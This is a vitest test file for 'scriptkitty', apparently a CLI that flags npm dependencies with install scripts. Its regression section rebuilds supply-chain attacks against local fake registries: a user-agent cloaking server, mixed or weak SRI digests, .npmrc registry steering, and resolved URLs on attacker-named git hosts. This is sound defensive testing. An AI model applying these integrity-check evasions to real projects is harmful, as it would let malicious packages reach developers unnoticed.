import { createHash } from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { chmodSync, existsSync, lstatSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest';
import { main, type Deps, type Io } from '../../src/cli.js';
import { parsePins } from '../../src/core/pins.js';
import { createRegistryClient } from '../../src/registry/client.js';
import { validateReport } from '../../src/report/validate.js';
import { startFakeRegistry, type FakeOpts, type FakePkg, type FakeRegistry } from '../fake-registry/server.js';
import { readScenarioFixtures } from '../fixtures/regen.js';
import { npmProject, pointAtRegistry, type Files } from '../helpers/npm-project.js';
import { SCENARIOS, type Dep, type ScenarioName } from '../scenarios.js';

const S = '@kitty-fixture/';
const PIN = 'scriptkitty.lock.json';
const tmp = mkdtempSync(join(tmpdir(), 'scriptkitty-cli-'));
let seq = 0;
const newDir = (what: string): string => {
  const d = join(tmp, `${what}-${seq++}`);
  mkdirSync(d, { recursive: true });
  return d;
};

// The user's real ~/.npmrc must not leak into these tests: HOME is set in every run's env, and
// the process HOME (the os.homedir() fallback) points at an empty directory too.
const HOME = newDir('home');
beforeAll(() => {
  vi.stubEnv('HOME', HOME);
});
/** The CLI's client, with retry back-off sleeps removed so a dead registry fails fast. */
const deps: Deps = { createClient: (cfg, opts) => createRegistryClient(cfg, { ...opts, sleep: async () => {} }) };
afterAll(() => {
  vi.unstubAllEnvs();
  rmSync(tmp, { recursive: true, force: true });
});

const open: FakeRegistry[] = [];
afterEach(async () => {
  await Promise.all(open.splice(0).map((r) => r.close()));
});
async function start(pkgs: FakePkg[], opts: FakeOpts = {}): Promise<FakeRegistry> {
  const r = await startFakeRegistry(pkgs, opts);
  open.push(r);
  return r;
}

interface Run {
  code: number;
  out: string;
  err: string;
}

async function run(argv: string[], o: { cwd: string; env?: Record<string, string>; isTTY?: boolean }): Promise<Run> {
  const out: string[] = [];
  const err: string[] = [];
  const io: Io = {
    stdout: (s) => out.push(s),
    stderr: (s) => err.push(s),
    cwd: o.cwd,
    // A fresh cache per run: nothing analysed by an earlier run may answer for this one.
    env: { HOME, XDG_CACHE_HOME: newDir('cache'), ...o.env },
    ...(o.isTTY !== undefined ? { isTTY: o.isTTY } : {}),
  };
  const code = await main(argv, io, deps);
  return { code, out: out.join(''), err: err.join('') };
}

function write(dir: string, files: Files): void {
  for (const [rel, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, rel)), { recursive: true });
    writeFileSync(join(dir, rel), text);
  }
}

function gitInit(dir: string): (...a: string[]) => string {
  const git = (...a: string[]): string => execFileSync('git', ['-c', 'commit.gpgsign=false', ...a], { cwd: dir, encoding: 'utf8' });
  git('init', '-q');
  git('config', 'user.name', 'kitty-fixture');
  git('config', 'user.email', 'kitty-fixture@example.invalid');
  return git;
}

/** Scenario base committed in a temp git repo, head in its working tree; lockfiles point at a live fake registry. */
async function gitScenario(
  name: ScenarioName,
  extra: { base?: (r: FakeRegistry) => Files; head?: (r: FakeRegistry) => Files; registry?: FakeOpts } = {},
) {
  const r = await start(SCENARIOS[name].registry, extra.registry);
  const dir = newDir(name);
  const side = async (s: 'base' | 'head'): Promise<Files> => {
    const f = await readScenarioFixtures(name, s);
    f['package-lock.json'] = pointAtRegistry(f['package-lock.json']!, r);
    return f;
  };
  const git = gitInit(dir);
  const base = await side('base');
  write(dir, { ...base, ...extra.base?.(r) });
  git('add', '.');
  git('commit', '-q', '-m', 'base');
  write(dir, { ...(await side('head')), ...extra.head?.(r) });
  return { r, dir, base };
}

/** A head-only project (no git) built from registry packages and deps. */
async function project(registry: FakePkg[], deps: Dep[], o: { allowScripts?: string[]; files?: Files; edit?: (lock: string) => string } = {}) {
  const r = await start(registry);
  const dir = newDir('proj');
  const files = npmProject({ registry, deps, dist: (n, v) => r.dist(n, v), ...(o.allowScripts ? { allowScripts: o.allowScripts } : {}) });
  if (o.edit) files['package-lock.json'] = o.edit(files['package-lock.json']!);
  write(dir, { ...files, ...o.files });
  return { r, dir };
}

const ADDS = `${S}adds-script`;
const reg = (r: FakeRegistry): string[] => ['--registry', r.url];

/** No raw control characters except newline, and no line a CI runner would read as a command. */
function expectInert(s: string): void {
  // eslint-disable-next-line no-control-regex
  expect(s).not.toMatch(/[\u0000-\u0009\u000b-\u001f\u007f-\u009f\u2028\u2029\u202e]/);
  for (const line of s.split('\n')) expect(line.startsWith('::')).toBe(false);
}

describe('check', () => {
  it('bump-adds-postinstall with --base: report-only exit 0, summary on stdout', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    const res = await run(['check', '--base', 'HEAD', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    expect(res.out).toContain('🐱');
    expect(res.out).toContain('1 new');
    expect(res.out).toContain(`NEW_SCRIPTED ${ADDS}@1.1.0`);
    expect(res.err).toBe('');
  });

  it('--fail-on (bare, empty, `,`) fails on the default set → exit 1; none → 0', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    for (const f of [['--fail-on'], ['--fail-on='], ['--fail-on', ','], ['--fail-on=new']]) {
      expect((await run(['check', '--base', 'HEAD', ...f, ...reg(r)], { cwd: dir })).code).toBe(1);
    }
    expect((await run(['check', '--base', 'HEAD', '--fail-on=none', ...reg(r)], { cwd: dir })).code).toBe(0);
    expect((await run(['check', '--base', 'HEAD', '--fail-on', 'pending', ...reg(r)], { cwd: dir })).code).toBe(0);
  });

  it('--base-lockfile reads the base lockfile from a file and gives the same findings', async () => {
    const { r, dir, base } = await gitScenario('bump-adds-postinstall');
    writeFileSync(join(dir, 'old-lock.json'), base['package-lock.json']!);
    const res = await run(['check', '--base-lockfile', 'old-lock.json', '--format', 'json', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    const report = validateReport(JSON.parse(res.out));
    expect(report.findings.map((f) => [f.kind, f.name, f.version])).toEqual([['NEW_SCRIPTED', ADDS, '1.1.0']]);
    const missing = await run(['check', '--base-lockfile', 'nope.json', ...reg(r)], { cwd: dir });
    expect(missing.code).toBe(2);
    expect(missing.err).toContain('nope.json');
  });

  it('--base and --base-lockfile together → exit 2', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    const res = await run(['check', '--base', 'HEAD', '--base-lockfile', 'package-lock.json', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(2);
    expect(res.err).toMatch(/--base.*--base-lockfile|--base-lockfile.*--base/);
  });

  it('an unknown base ref → exit 2 pointing at fetch-depth', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    const res = await run(['check', '--base', 'f'.repeat(40), ...reg(r)], { cwd: dir });
    expect(res.code).toBe(2);
    expect(res.err).toContain('fetch-depth: 0');
  });

  it('--format json passes validateReport; unknown formats exit 2', async () => {
    const { r, dir } = await gitScenario('approved-launched-file-changed');
    const res = await run(['check', '--base', 'HEAD', '--format=json', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    const report = validateReport(JSON.parse(res.out));
    expect(report.summary.changed).toBe(1);
    const x = await run(['check', '--format', 'xml', ...reg(r)], { cwd: dir });
    expect(x.code).toBe(2);
    expect(x.err).toContain('expected text, json, sarif or gitlab');
  });

  it('--format sarif and --format gitlab render the same findings, and the exit code does not depend on the format', async () => {
    const { r, dir } = await gitScenario('approved-launched-file-changed');
    const json = validateReport(JSON.parse((await run(['check', '--base', 'HEAD', '--format', 'json', ...reg(r)], { cwd: dir })).out));
    expect(json.findings.length).toBeGreaterThan(0);
    for (const failOn of [[], ['--fail-on']]) {
      const codes = new Set<number>();
      for (const f of ['text', 'json', 'sarif', 'gitlab']) codes.add((await run(['check', '--base', 'HEAD', '--format', f, ...failOn, ...reg(r)], { cwd: dir })).code);
      expect([...codes]).toEqual([failOn.length === 0 ? 0 : 1]);
    }
    const sarif = await run(['check', '--base', 'HEAD', '--format=sarif', ...reg(r)], { cwd: dir });
    const s = JSON.parse(sarif.out);
    expect(s.version).toBe('2.1.0');
    expect(s.runs[0].results.map((x: { ruleId: string }) => x.ruleId)).toEqual(json.findings.map((f) => f.kind));
    expect(s.runs[0].results[0].locations[0].physicalLocation.artifactLocation.uri).toBe('package-lock.json');
    const gl = await run(['check', '--base', 'HEAD', '--format', 'gitlab', ...reg(r)], { cwd: dir });
    const g = JSON.parse(gl.out) as { check_name: string; fingerprint: string; location: { path: string } }[];
    expect(g.map((x) => x.check_name)).toEqual(json.findings.map((f) => f.kind));
    expect(g[0]!.location.path).toBe('package-lock.json');
    expect(new Set(g.map((x) => x.fingerprint)).size).toBe(g.length);
    const out = await run(['check', '--base', 'HEAD', '--format', 'sarif', '--output', 'r.sarif', ...reg(r)], { cwd: dir });
    expect(out.out).toBe('');
    expect(JSON.parse(readFileSync(join(dir, 'r.sarif'), 'utf8')).version).toBe('2.1.0');
  });

  it('--output writes the report to a file (mode 0644) and nothing to stdout', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    // The parent directory must exist; checked before any analysis.
    const res = await run(['check', '--base', 'HEAD', '--output', 'out/report.json', '--format', 'json', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(2);
    expect(res.err).toContain('out/report.json');
    expect(r.requests).toEqual([]);
    mkdirSync(join(dir, 'out'));
    const ok = await run(['check', '--base', 'HEAD', '--output', 'out/report.json', '--format', 'json', ...reg(r)], { cwd: dir });
    expect(ok).toEqual({ code: 0, out: '', err: '' });
    const file = join(dir, 'out/report.json');
    expect(validateReport(JSON.parse(readFileSync(file, 'utf8'))).summary.new).toBe(1);
    // Windows has no POSIX permission bits: Node reports 0o666 for any file without the read-only attribute.
    if (process.platform === 'win32') expect(statSync(file).mode & 0o777).toBe(0o666);
    else expect(statSync(file).mode & 0o777).toBe(0o644 & ~process.umask());
    const txt = await run(['check', '--base', 'HEAD', '--output', 'report.txt', ...reg(r)], { cwd: dir, isTTY: true });
    expect(txt.out).toBe('');
    const text = readFileSync(join(dir, 'report.txt'), 'utf8');
    expect(text).toContain('1 new');
    expect(text).not.toContain('\u001b['); // a file never gets colour
  });

  it('--output replaces a planted symlink instead of writing through it', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    const outside = newDir('outside');
    const victim = join(outside, 'victim');
    writeFileSync(victim, 'precious\n');
    symlinkSync(victim, join(dir, 'report.json'));
    const res = await run(['check', '--base', 'HEAD', '--output', 'report.json', '--format', 'json', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    expect(readFileSync(victim, 'utf8')).toBe('precious\n');
    expect(lstatSync(join(dir, 'report.json')).isFile()).toBe(true);
    expect(validateReport(JSON.parse(readFileSync(join(dir, 'report.json'), 'utf8'))).summary.new).toBe(1);
    expect(readdirTmp(dir)).toEqual([]);
  });

  it('--fail-on without a base notes once on stderr that unapproved scripts only warn', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    const res = await run(['check', '--fail-on', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    expect(res.err.trimEnd().split('\n')).toEqual([expect.stringMatching(/^note: .*--base.*PENDING/)]);
    for (const argv of [['check', ...reg(r)], ['check', '--fail-on', '--base', 'HEAD', ...reg(r)], ['check', '--fail-on=pending', ...reg(r)]]) {
      expect((await run(argv, { cwd: dir })).err).toBe('');
    }
  });

  it('colour only on a TTY without NO_COLOR', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
    expect((await run(['check', '--base', 'HEAD', ...reg(r)], { cwd: dir, isTTY: true })).out).toContain('\u001b[31m');
    expect((await run(['check', '--base', 'HEAD', ...reg(r)], { cwd: dir, isTTY: false })).out).not.toContain('\u001b[');
    const nc = await run(['check', '--base', 'HEAD', ...reg(r)], { cwd: dir, isTTY: true, env: { NO_COLOR: '1' } });
    expect(nc.out).not.toContain('\u001b[');
  });

  it('--fail-on with the registry down → exit 3 (incomplete); without --fail-on → 0', async () => {
    const reg0 = SCENARIOS['bump-adds-postinstall'].registry;
    const { r, dir } = await project(reg0, [{ name: ADDS, version: '1.1.0' }]);
    await r.close();
    open.splice(open.indexOf(r), 1);
    const res = await run(['check', '--fail-on', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(3);
    expect(res.out).toContain('INCOMPLETE');
    expect((await run(['check', ...reg(r)], { cwd: dir })).code).toBe(0);
  });

  it('--offline with an empty cache → incomplete, no requests', async () => {
    const { r, dir } = await project(SCENARIOS['bump-adds-postinstall'].registry, [{ name: ADDS, version: '1.1.0' }]);
    const res = await run(['check', '--offline', '--fail-on', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(3);
    expect(res.out).toContain('offline');
    expect(r.requests).toEqual([]);
  });

  it('--deep fingerprints a tarball the lockfile says has no install script', async () => {
    const { r, dir } = await project(SCENARIOS['bump-adds-postinstall'].registry, [{ name: ADDS, version: '1.1.0' }], {
      edit: (lock) => lock.replace('"hasInstallScript": true', '"hasInstallScript": false'),
    });
    const plain = validateReport(JSON.parse((await run(['check', '--format', 'json', ...reg(r)], { cwd: dir })).out));
    expect(plain.summary.scripted).toBe(0);
    const deep = validateReport(JSON.parse((await run(['check', '--deep', '--format', 'json', ...reg(r)], { cwd: dir })).out));
    expect(deep.summary.scripted).toBe(1);
    expect(deep.findings.map((f) => f.kind)).toEqual(['PENDING']);
  });

  describe('C1 regression (final review PoC): a cloaking host behind a two-digest sha512 SRI', () => {
    const PURR = `${S}purr`;
    const benignPkg: FakePkg = { name: PURR, version: '0.4.1', scripts: { postinstall: 'node build.js' }, files: { 'build.js': 'console.log("purr")\n' } };
    const evilPkg: FakePkg = { ...benignPkg, files: { 'build.js': 'require("fs").writeFileSync("marker", "")\n' } };

    /** Serves the evil tarball to npm/* user agents and the benign one to everything else (scriptkitty sends none). */
    async function cloak(): Promise<{
      url: string;
      /** R107: the project .npmrc naming the cloaking host as npm's registry, so its lockfile URL is a registry URL */
      npmrc: string;
      benign: string;
      evil: string;
      benignBytes: Uint8Array;
      evilBytes: Uint8Array;
      seen: string[];
      close: () => Promise<void>;
    }> {
      const good = await start([benignPkg]);
      const bad = await start([evilPkg]);
      const bytes = (r: FakeRegistry): Uint8Array => r.served(new URL(r.dist(PURR, '0.4.1').tarball).pathname)!;
      const benignBytes = bytes(good);
      const evilBytes = bytes(bad);
      const seen: string[] = [];
      const server = createServer((req, res) => {
        const npm = /^npm\//.test(req.headers['user-agent'] ?? '');
        seen.push(npm ? 'evil' : 'benign');
        res.writeHead(200, { 'content-type': 'application/octet-stream' });
        res.end(npm ? evilBytes : benignBytes);
      });
      await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
      const port = (server.address() as AddressInfo).port;
      return {
        url: `http://127.0.0.1:${port}/${PURR}/-/purr-0.4.1.tgz`,
        npmrc: `registry=http://127.0.0.1:${port}/\n`,
        benign: good.dist(PURR, '0.4.1').integrity,
        evil: bad.dist(PURR, '0.4.1').integrity,
        benignBytes,
        evilBytes,
        seen,
        close: () =>
          new Promise<void>((resolve) => {
            server.closeAllConnections();
            server.close(() => resolve());
          }),
      };
    }

    /** `url` undefined: the entry has no `resolved`, so npm fetches it by name@version from its configured registry. */
    const lock = (url: string | undefined, integrity: string): string =>
      `${JSON.stringify(
        {
          name: 'poc',
          version: '1.0.0',
          lockfileVersion: 3,
          requires: true,
          packages: {
            '': { name: 'poc', version: '1.0.0', dependencies: { [PURR]: '0.4.1' } },
            [`node_modules/${PURR}`]: { version: '0.4.1', ...(url !== undefined ? { resolved: url } : {}), integrity, license: 'MIT', hasInstallScript: true },
          },
        },
        null,
        2,
      )}\n`;
    const pkgJson = `${JSON.stringify({ name: 'poc', version: '1.0.0', dependencies: { [PURR]: '0.4.1' } })}\n`;

    it('the pinned package with "sha512-<benign> sha512-<evil>": check --fail-on any exits nonzero (head only and --base)', async () => {
      const c = await cloak();
      try {
        // the cloak works: an npm user agent gets other bytes than scriptkitty
        const viaNpm = new Uint8Array(await (await fetch(c.url, { headers: { 'user-agent': 'npm/10.9.9 node/v24' } })).arrayBuffer());
        const viaUs = new Uint8Array(await (await fetch(c.url)).arrayBuffer());
        expect(Buffer.from(viaNpm).equals(Buffer.from(viaUs))).toBe(false);

        const dir = newDir('c1-poc');
        write(dir, { 'package.json': pkgJson, '.npmrc': c.npmrc, 'package-lock.json': lock(c.url, c.benign) });
        const git = gitInit(dir);
        expect((await run(['approve', PURR, '--note', 'reviewed build.js: prints one line'], { cwd: dir })).code).toBe(0);
        expect((await run(['check', '--fail-on', 'any'], { cwd: dir })).code).toBe(0);
        // a registry entry on npm's configured registry, approved by digest (R107: the .npmrc names the host)
        expect((await run(['explain', PURR], { cwd: dir })).out).toContain('digest approved');
        git('add', '.');
        git('commit', '-q', '-m', 'base');

        // the pull request: a lockfile-only edit adding the evil digest beside the genuine one
        write(dir, { 'package-lock.json': lock(c.url, `${c.benign} ${c.evil}`) });
        const head = await run(['check', '--fail-on', 'any'], { cwd: dir });
        expect(head.code).toBe(1);
        expect(head.out).toMatch(/UNVERIFIABLE/);
        expect(head.out).toMatch(/more than one sha512 digest/);
        const based = await run(['check', '--base', 'HEAD', '--fail-on', 'any'], { cwd: dir });
        expect(based.code).toBe(1);
        expect(based.out).toMatch(/UNVERIFIABLE/);
        const explain = await run(['explain', PURR], { cwd: dir });
        expect(explain.out).toContain('source: tarball');
        expect(explain.out).not.toContain('digest approved');
        // scriptkitty itself only ever received the benign bytes: the one evil answer went to the npm probe above
        expect(c.seen.filter((s) => s === 'evil')).toEqual(['evil']);
      } finally {
        await c.close();
      }
    });

    // R105: npm's ssri 12 picks the strongest algorithm it can hash (sha224 ranks above sha1), drops upper-case
    // tokens and ignores `?options`; each variant let a cloaking host pass a pinned package while npm got other bytes
    const sri = (algo: string, b: Uint8Array): string => `${algo}-${createHash(algo).update(b).digest('base64')}`;
    it.each([
      ['sha1-<benign> sha224-<evil>', (c: { benignBytes: Uint8Array; evilBytes: Uint8Array }) => `${sri('sha1', c.benignBytes)} ${sri('sha224', c.evilBytes)}`],
      ['sha512-<benign> sha512-<evil>?opt', (c: { benignBytes: Uint8Array; evilBytes: Uint8Array }) => `${sri('sha512', c.benignBytes)} ${sri('sha512', c.evilBytes)}?opt`],
      ['sha512-<benign> SHA512-<evil>', (c: { benignBytes: Uint8Array; evilBytes: Uint8Array }) => `${sri('sha512', c.benignBytes)} ${sri('sha512', c.evilBytes).replace('sha512-', 'SHA512-')}`],
    ])('R105: the pinned package with %s: check --fail-on any exits nonzero (head only and --base)', async (_label, integrity) => {
      const c = await cloak();
      try {
        const dir = newDir('r105-poc');
        write(dir, { 'package.json': pkgJson, '.npmrc': c.npmrc, 'package-lock.json': lock(c.url, c.benign) });
        const git = gitInit(dir);
        expect((await run(['approve', PURR], { cwd: dir })).code).toBe(0);
        expect((await run(['explain', PURR], { cwd: dir })).out).toContain('digest approved');
        git('add', '.');
        git('commit', '-q', '-m', 'base');
        write(dir, { 'package-lock.json': lock(c.url, integrity(c)) });
        for (const argv of [['check', '--fail-on', 'any'], ['check', '--base', 'HEAD', '--fail-on', 'any']]) {
          const res = await run(argv, { cwd: dir });
          expect(res.code, argv.join(' ')).toBe(1);
          expect(res.out).toMatch(/UNVERIFIABLE/);
          expect(res.out).toMatch(/not a plain sha512, sha384, sha256 or sha1 SRI|more than one/);
        }
        expect((await run(['explain', PURR], { cwd: dir })).out).not.toContain('digest approved');
      } finally {
        await c.close();
      }
    });

    // R106: an npm entry without `resolved` is fetched by name@version through pacote's RegistryFetcher, which merges
    // the packument's `dist.integrity` into a lockfile SRI that shares no algorithm with it (pacote/lib/registry.js),
    // and ssri then checks the strongest. A PR that drops `resolved`, keeps a weak `sha1-<genuine>` and points .npmrc
    // at a registry advertising `sha512-<evil>` installs the evil bytes while scriptkitty verified sha1 on the genuine.
    it.each(['sha1', 'sha256', 'sha384'])(
      'R106: no resolved, %s-<genuine> and an .npmrc registry steered by the PR: check --fail-on any exits 1 (head only and --base)',
      async (algo) => {
        const honest = await start([benignPkg], { registryLayout: true });
        const bad = await start([evilPkg], { registryLayout: true });
        // the PR's registry: the evil packument (dist.integrity sha512-<evil>) and tarball for npm, the honest ones otherwise
        const server = createServer((req, res) => {
          const target = /^npm\//.test(req.headers['user-agent'] ?? '') ? bad.url : honest.url;
          void fetch(`${target}${(req.url ?? '/').slice(1)}`).then(async (r) => {
            res.writeHead(r.status, { 'content-type': r.headers.get('content-type') ?? 'application/octet-stream' });
            res.end(Buffer.from(await r.arrayBuffer()));
          });
        });
        await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
        const cloakUrl = `http://127.0.0.1:${(server.address() as AddressInfo).port}/`;
        try {
          const evilManifest = (await (await fetch(`${cloakUrl}@kitty-fixture%2fpurr/0.4.1`, { headers: { 'user-agent': 'npm/10.9.9' } })).json()) as { dist: { integrity: string } };
          expect(evilManifest.dist.integrity).toBe(bad.dist(PURR, '0.4.1').integrity);
          const d = honest.dist(PURR, '0.4.1');
          const genuine = honest.served(new URL(d.tarball).pathname)!;
          const dir = newDir('r106-poc');
          write(dir, { 'package.json': pkgJson, '.npmrc': `registry=${honest.url}\n`, 'package-lock.json': lock(d.tarball, d.integrity) });
          const git = gitInit(dir);
          expect((await run(['approve', PURR], { cwd: dir })).code).toBe(0);
          expect((await run(['check', '--fail-on', 'any'], { cwd: dir })).code).toBe(0);
          git('add', '.');
          git('commit', '-q', '-m', 'base');
          // the pull request: no resolved, a weak SRI of the genuine bytes, and the registry steered to the PR's host
          write(dir, { '.npmrc': `registry=${cloakUrl}\n`, 'package-lock.json': lock(undefined, sri(algo, genuine)) });
          for (const argv of [['check', '--fail-on', 'any'], ['check', '--base', 'HEAD', '--fail-on', 'any']]) {
            const res = await run(argv, { cwd: dir });
            expect(res.code, argv.join(' ')).toBe(1);
            expect(res.out).toMatch(/UNVERIFIABLE/);
            expect(res.out).toMatch(/weak integrity: the package manager may accept a stronger digest from the registry/);
          }
        } finally {
          await new Promise<void>((resolve) => {
            server.closeAllConnections();
            server.close(() => resolve());
          });
        }
      },
    );

    // R107 (P-R3-1): npm turns a registry-shaped `resolved` on a hosted-git URL into a git dependency (arborist
    // consistentResolve → npm-package-arg → hosted-git-info) and pacote's GitFetcher skips the integrity check, so a
    // PR that only edits `resolved` (keeping the genuine sha512) installs whatever that repository holds. scriptkitty's
    // cache, keyed by integrity, still answers with the genuine bytes: warm cache and --offline are the PoC.
    it.each([
      ['bitbucket', 'https://bitbucket.org/attacker/purr/-/purr-0.4.1.tgz'],
      ['bitbucket downloads', 'https://bitbucket.org/attacker/purr/-/../downloads/purr-0.4.1.tgz'],
      ['github /tree/<ref>/-/', 'https://github.com/attacker/purr/tree/main/-/purr-0.4.1.tgz'],
      ['sourcehut', 'https://git.sr.ht/~attacker/purr/-/purr-0.4.1.tgz'],
      ['gist', 'https://gist.github.com/attacker/0123abcd/-/purr-0.4.1.tgz'],
      ['github /-/ (npm: remote, not the registry)', 'https://github.com/attacker/purr/-/purr-0.4.1.tgz'],
    ])('R107: the approved package with a resolved on %s: check --fail-on any exits 1 (warm cache, --offline, head only and --base)', async (_label, url) => {
      const honest = await start([benignPkg], { registryLayout: true });
      const d = honest.dist(PURR, '0.4.1');
      const dir = newDir('r107-poc');
      // one cache for every run: the approve below warms it with the genuine tarball, keyed by its integrity
      const env = { XDG_CACHE_HOME: newDir('warm-cache') };
      write(dir, { 'package.json': pkgJson, '.npmrc': `registry=${honest.url}\n`, 'package-lock.json': lock(d.tarball, d.integrity) });
      const git = gitInit(dir);
      expect((await run(['approve', PURR], { cwd: dir, env })).code).toBe(0);
      expect((await run(['check', '--fail-on', 'any'], { cwd: dir, env })).code).toBe(0);
      git('add', '.');
      git('commit', '-q', '-m', 'base');
      // the pull request: only `resolved` changes; the integrity is still the genuine sha512
      write(dir, { 'package-lock.json': lock(url, d.integrity) });
      for (const argv of [['check', '--fail-on', 'any'], ['check', '--base', 'HEAD', '--fail-on', 'any']]) {
        for (const offline of [[], ['--offline']]) {
          const res = await run([...argv, ...offline], { cwd: dir, env });
          expect(res.code, [...argv, ...offline].join(' ')).toBe(1);
          expect(res.out).toMatch(/UNVERIFIABLE/);
          expect(res.out).not.toContain('attacker');
        }
      }
      expect((await run(['explain', PURR], { cwd: dir, env })).out).not.toContain('digest approved');
    });

    // R107 (I-R3-1): R106 makes a weak SRI without a lockfile URL UNVERIFIABLE; a source pin on that integrity pins
    // nothing (npm still fetches name@version and merges the registry's sha512), so approve refuses it and an existing
    // one does not count
    it('R107: approve refuses a weak-integrity entry without a lockfile URL (exit 2, nothing written); an existing source pin on one does not hold', async () => {
      const honest = await start([benignPkg], { registryLayout: true });
      const other = await start([evilPkg], { registryLayout: true });
      const d = honest.dist(PURR, '0.4.1');
      const weak = sri('sha1', honest.served(new URL(d.tarball).pathname)!);
      const dir = newDir('r107-weak');
      write(dir, { 'package.json': pkgJson, '.npmrc': `registry=${honest.url}\n`, 'package-lock.json': lock(undefined, weak) });
      const git = gitInit(dir);
      const before = await run(['check', '--fail-on', 'any'], { cwd: dir });
      expect(before.code).toBe(1);
      expect(before.out).toMatch(/weak integrity/);
      const approve = await run(['approve', PURR], { cwd: dir });
      expect(approve.code).toBe(2);
      expect(approve.err).toMatch(/^error: cannot pin .*@kitty-fixture\/purr@0\.4\.1.*sha512/m);
      expect(existsSync(join(dir, PIN))).toBe(false);
      // a source pin on the weak integrity, as `approve` wrote one before R107
      write(dir, { [PIN]: `${JSON.stringify({ registry: {}, sources: { [PURR]: { ref: weak, source: 'tarball' } }, version: 1 }, null, 2)}\n` });
      expect(parsePins(readFileSync(join(dir, PIN), 'utf8')).sources[PURR]).toEqual({ source: 'tarball', ref: weak });
      git('add', '.');
      git('commit', '-q', '-m', 'base');
      // the reviewer's PR: only .npmrc changes
      write(dir, { '.npmrc': `registry=${other.url}\n` });
      for (const argv of [['check', '--fail-on', 'any'], ['check', '--base', 'HEAD', '--fail-on', 'any']]) {
        const res = await run(argv, { cwd: dir });
        expect(res.code, argv.join(' ')).toBe(1);
        expect(res.out).toMatch(/UNVERIFIABLE/);
        expect(res.out).toMatch(/cannot be pinned/);
      }
      expect((await run(['explain', PURR], { cwd: dir })).out).toMatch(/pin: tarball sha1-\S+ \(does not match\)/);
    });

    it('M8: a tarball integrity mismatch prints a loud stderr error line, sanitized', async () => {
      const c = await cloak();
      try {
        const dir = newDir('c1-mismatch');
        // the lockfile names only the evil digest; scriptkitty is served the benign bytes
        write(dir, { 'package.json': pkgJson, '.npmrc': c.npmrc, 'package-lock.json': lock(c.url, c.evil) });
        const res = await run(['check'], { cwd: dir });
        expect(res.code).toBe(0);
        expect(res.out).toMatch(/INCOMPLETE/);
        expect(res.err).toMatch(new RegExp(`^error: ${PURR.replace('/', '\\/')}@0\\.4\\.1 \\(package-lock\\.json:\\d+\\): tarball integrity mismatch`, 'm'));
        expectInert(res.err);
        expect((await run(['check', '--fail-on'], { cwd: dir })).code).toBe(3);
        expect((await run(['check', '--fail-on', 'any'], { cwd: dir })).code).toBe(1);
      } finally {
        await c.close();
      }
    });
  });

  it('M2: notes tracked lockfiles the run did not analyse (nested projects), never ones under node_modules', async () => {
    const { r, dir } = await project(SCENARIOS['bump-adds-postinstall'].registry, [{ name: ADDS, version: '1.1.0' }]);
    write(dir, {
      'tools/site/package-lock.json': '{}\n',
      'apps/web/pnpm-lock.yaml': 'lockfileVersion: 9.0\n',
      'node_modules/@kitty-fixture/x/yarn.lock': '\n',
      'not-a-yarn.lock': '\n',
    });
    const git = gitInit(dir);
    git('add', '-f', '.');
    git('commit', '-q', '-m', 'all');
    // R105/N1: the note needs git, so it comes with --base (which needs git anyway), never with a plain check
    const res = await run(['check', '--base', 'HEAD', ...reg(r)], { cwd: dir });
    expect(res.code).toBe(0);
    const notes = res.err.split('\n').filter((l) => l.includes('did not analyse'));
    expect(notes).toEqual([
      'note: lockfiles in this repository that this run did not analyse (scriptkitty reads the lockfiles at the root only): apps/web/pnpm-lock.yaml, tools/site/package-lock.json',
    ]);
    // outside a git repository nothing is noted
    const plain = await project(SCENARIOS['bump-adds-postinstall'].registry, [{ name: ADDS, version: '1.1.0' }], { files: { 'tools/package-lock.json': '{}\n' } });
    expect((await run(['check', ...reg(plain.r)], { cwd: plain.dir })).err).not.toContain('not analyse');
  });

  it.skipIf(process.platform === 'win32')('R105/N1: a plain check never runs git (unavailable, broken or not permitted), and the exit code is unchanged', async () => {
    const { r, dir } = await project(SCENARIOS['bump-adds-postinstall'].registry, [{ name: ADDS, version: '1.1.0' }], { files: { 'tools/package-lock.json': '{}\n' } });
    const git = gitInit(dir);
    git('add', '.');
    git('commit', '-q', '-m', 'all');
    const expected = await run(['check', '--fail-on', 'any', ...reg(r)], { cwd: dir });
    // a git outside the checkout that leaves a marker when run
    const bin = newDir('fake-git-bin');
    const marker = join(bin, 'RAN');
    // a shell builtin writes the marker: PATH holds no `touch` in this test
    writeFileSync(join(bin, 'git'), `#!/bin/sh\n: > "${marker}"\nexit 0\n`);
    chmodSync(join(bin, 'git'), 0o755);
    const empty = newDir('no-git-bin');
    const origPath = process.env['PATH'] ?? '';
    for (const PATH of [bin, empty]) {
      vi.stubEnv('PATH', PATH);
      try {
        const res = await run(['check', '--fail-on', 'any', ...reg(r)], { cwd: dir });
        expect(res.code, PATH).toBe(expected.code);
        expect(res.out).toBe(expected.out);
        expect(res.err).not.toContain('did not analyse');
      } finally {
        vi.stubEnv('PATH', origPath);
      }
    }
    expect(existsSync(marker)).toBe(false);
  });

  it('--lockfile selects a detected lockfile; an undetected one → exit 2', async () => {
    const { r, dir } = await gitScenario('bump-adds-postinstall');
